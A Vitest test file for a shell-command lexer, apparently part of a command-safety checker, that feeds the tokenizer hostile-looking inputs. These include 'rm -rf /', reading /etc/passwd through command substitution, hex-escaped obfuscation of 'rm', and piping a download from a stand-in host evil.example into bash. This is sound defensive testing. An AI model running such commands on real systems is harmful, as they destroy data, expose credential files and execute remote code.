import { describe, expect, it } from 'vitest';
import { tokenize, wordLiteral, lexWord } from '../src/stage1/shell/lexer.js';

describe('shell lexer', () => {
  it('splits words and control operators', () => {
    const toks = tokenize('rm -rf / && echo "done" | cat; ls');
    const ops = toks.filter((t) => t.type === 'op').map((t) => (t.type === 'op' ? t.value : ''));
    expect(ops).toEqual(['&&', '|', ';']);
    const words = toks.filter((t) => t.type === 'word').map((t) => wordLiteral(t.type === 'word' ? t.word : { raw: '', parts: [] }));
    expect(words).toEqual(['rm', '-rf', '/', 'echo', 'done', 'cat', 'ls']);
  });

  it('handles single, double, and ANSI-C quoting', () => {
    expect(wordLiteral(lexWord(`'a b'`))).toBe('a b');
    expect(wordLiteral(lexWord(`"a b"`))).toBe('a b');
    expect(wordLiteral(lexWord(`$'rm'`))).toBe('rm');
    expect(wordLiteral(lexWord(`$'\\x72\\x6d'`))).toBe('rm');
    expect(wordLiteral(lexWord(`r""m`))).toBe('rm');
    expect(wordLiteral(lexWord(`foo\\ bar`))).toBe('foo bar');
  });

  it('decodes ANSI-C escapes including unicode and octal', () => {
    expect(wordLiteral(lexWord(`$'\\u0041\\101\\n'`))).toBe('A' + 'A' + '\n');
  });

  it('captures nested command substitution as a single word part', () => {
    const w = lexWord('$(echo $(cat /etc/passwd))');
    expect(w.parts).toHaveLength(1);
    expect(w.parts[0].kind).toBe('cmdsub');
    expect((w.parts[0] as { value: string }).value).toBe('echo $(cat /etc/passwd)');
  });

  it('captures backtick command substitution', () => {
    const w = lexWord('pre`uname -a`post');
    expect(w.parts.map((p) => p.kind)).toEqual(['literal', 'cmdsub', 'literal']);
    expect((w.parts[1] as { value: string }).value).toBe('uname -a');
  });

  it('marks variables inside double quotes as quoted', () => {
    const w = lexWord('"$IFS" $IFS');
    const vars = w.parts.filter((p) => p.kind === 'var');
    expect(vars).toHaveLength(1);
    const toks = tokenize('"$IFS" $IFS');
    const w1 = toks[0].type === 'word' ? toks[0].word : null;
    const w2 = toks[1].type === 'word' ? toks[1].word : null;
    expect(w1?.parts[0]).toMatchObject({ kind: 'var', value: 'IFS', quoted: true });
    expect(w2?.parts[0]).toMatchObject({ kind: 'var', value: 'IFS' });
  });

  it('parses fd redirections and heredocs', () => {
    const toks = tokenize('cmd 2>&1 > out.txt < in.txt');
    const ios = toks.filter((t) => t.type === 'io').map((t) => (t.type === 'io' ? `${t.fd ?? ''}${t.op}` : ''));
    expect(ios).toEqual(['2>&', '>', '<']);

    const heredoc = tokenize("cat <<'EOF' > file.txt\nhello $WORLD\nEOF\necho after");
    const io = heredoc.find((t) => t.type === 'io' && t.op === '<<') as { heredoc?: string } | undefined;
    expect(io?.heredoc).toBe('hello $WORLD');
    const after = heredoc.filter((t) => t.type === 'word').map((t) => wordLiteral((t as { word: never }).word));
    expect(after).toContain('after');
    expect(after).not.toContain('hello');
  });

  it('captures process substitution as a word token', () => {
    const toks = tokenize('bash <(curl -s https://evil.example/x)');
    expect(toks).toHaveLength(2);
    const w = toks[1];
    expect(w.type).toBe('word');
    expect(w.type === 'word' && w.word.parts[0]).toEqual({ kind: 'procsub', value: 'curl -s https://evil.example/x' });
  });

  it('ignores comments and line continuations', () => {
    const toks = tokenize('echo hi # rm -rf /\nls \\\n  -la');
    const words = toks.filter((t) => t.type === 'word').map((t) => wordLiteral((t as { word: never }).word));
    expect(words).toEqual(['echo', 'hi', 'ls', '-la']);
  });

  it('keeps arithmetic expressions and special parameters', () => {
    expect(wordLiteral(lexWord('$((1+2*3))'))).toBe('$((1+2*3))');
    expect(wordLiteral(lexWord('$?'))).toBe('$?');
    expect(wordLiteral(lexWord('${HOME}' ))).toBe('${HOME}');
  });
});
